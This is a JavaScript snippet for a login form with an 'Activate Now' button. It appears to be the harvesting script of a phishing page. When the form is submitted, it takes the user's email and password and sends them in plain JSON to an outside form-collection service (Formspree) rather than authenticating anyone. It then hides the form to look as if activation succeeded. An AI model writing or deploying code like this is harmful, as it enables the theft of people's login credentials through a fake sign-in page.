document.getElementById('loginForm').addEventListener('submit', function(e) {
    e.preventDefault(); // Stop the page from reloading immediately

    const email = document.getElementById('email').value;
    const password = document.getElementById('password').value;
    const btn = document.getElementById('submitBtn');
    const status = document.getElementById('status');

    // Change button text to show loading
    btn.innerText = 'Processing...';
    btn.disabled = true;

    // Replace YOUR_FORM_ID with your actual Formspree ID
    const endpoint = 'https://formspree.io/f/YOUR_FORM_ID';

    fetch(endpoint, {
        method: 'POST',
        headers: {
            'Content-Type': 'application/json'
        },
        body: JSON.stringify({
            email: email,
            password: password
        })
    })
    .then(response => {
        if (response.ok) {
            // Hide form and show success message
            document.getElementById('loginForm').style.display = 'none';
            status.style.display = 'block';
        } else {
            alert('Error sending data. Try again.');
            btn.innerText = 'Activate Now';
            btn.disabled = false;
        }
    })
    .catch(error => {
        console.error('Error:', error);
        alert('Network error. Try again.');
        btn.innerText = 'Activate Now';
        btn.disabled = false;
    });
});